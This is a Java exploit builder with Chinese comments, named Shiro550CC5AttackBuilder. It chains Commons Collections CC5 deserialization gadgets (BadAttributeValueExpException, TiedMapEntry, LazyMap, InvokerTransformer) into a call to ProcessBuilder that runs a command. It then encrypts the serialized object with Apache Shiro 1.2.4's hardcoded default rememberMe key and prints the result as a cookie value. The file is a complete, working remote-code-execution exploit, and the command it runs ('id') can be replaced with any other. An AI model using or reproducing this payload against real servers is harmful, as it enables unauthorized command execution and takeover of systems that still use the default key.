import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;
import org.apache.shiro.codec.Base64;
import org.apache.shiro.crypto.AesCipherService;
import org.apache.shiro.util.ByteSource;

import javax.management.BadAttributeValueExpException;
import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.Map;

public class Shiro550CC5AttackBuilder {
    public static void main(String[] args) throws Exception {
        // 1. 先定义最终执行命令的 Transformer 链。
        // 这部分和 CC7 后半段一致：最终调用 ProcessBuilder("id").inheritIO().start()。
        Transformer[] realTransformers = new Transformer[]{
                new ConstantTransformer(ProcessBuilder.class),
                new InvokerTransformer(
                        "getConstructor",
                        new Class[]{Class[].class},
                        new Object[]{new Class[]{String[].class}}
                ),
                new InvokerTransformer(
                        "newInstance",
                        new Class[]{Object[].class},
                        new Object[]{new Object[]{new String[]{"id"}}}
                ),
                new InvokerTransformer("inheritIO", new Class[0], new Object[0]),
                new InvokerTransformer("start", new Class[0], new Object[0])
        };

        // 2. 构造对象图时先使用无害 Transformer，避免本地构造 payload 时提前执行命令。
        ChainedTransformer chain = new ChainedTransformer(new Transformer[]{
                new ConstantTransformer(1)
        });

        // 3. CC5 的核心是 BadAttributeValueExpException -> TiedMapEntry -> LazyMap。
        // 反序列化 BadAttributeValueExpException 时会触发 val.toString()。
        // 如果 val 是 TiedMapEntry，就会继续触发 TiedMapEntry.getValue() -> LazyMap.get()。
        Map innerMap = new HashMap();
        Map lazyMap = LazyMap.decorate(innerMap, chain);
        TiedMapEntry entry = new TiedMapEntry(lazyMap, "shiro");

        BadAttributeValueExpException payload = new BadAttributeValueExpException(null);

        Field valField = BadAttributeValueExpException.class.getDeclaredField("val");

        // 标准 CC5 依赖 JDK 8 中 val 字段可以保存任意 Object。
        // 现代 JDK 中该字段已经变成 String，无法再塞入 TiedMapEntry。
        if (!Object.class.equals(valField.getType())) {
            throw new IllegalStateException(
                    "当前 JDK 中 BadAttributeValueExpException.val 字段类型是 "
                            + valField.getType().getName()
                            + "，标准 CC5 需要该字段能保存 Object。请使用 JDK 8 环境验证 CC5。"
            );
        }

        valField.setAccessible(true);
        valField.set(payload, entry);

        // 4. 对象图准备好后，再把无害 Transformer 替换成真实命令链。
        Field transformersField = ChainedTransformer.class.getDeclaredField("iTransformers");
        transformersField.setAccessible(true);
        transformersField.set(chain, realTransformers);

        // 5. 序列化 CC5 对象图。
        ByteArrayOutputStream serializedBytes = new ByteArrayOutputStream();
        try (ObjectOutputStream out = new ObjectOutputStream(serializedBytes)) {
            out.writeObject(payload);
        }

        // 6. 使用 Shiro 1.2.4 默认 rememberMe 密钥加密 payload，并输出 Cookie 值。
        byte[] key = Base64.decode("kPH+bIxk5D2deZiIxcaaaA==");
        AesCipherService cipherService = new AesCipherService();
        ByteSource encrypted = cipherService.encrypt(serializedBytes.toByteArray(), key);
        String rememberMe = Base64.encodeToString(encrypted.getBytes());

        System.out.println(rememberMe);
    }
}
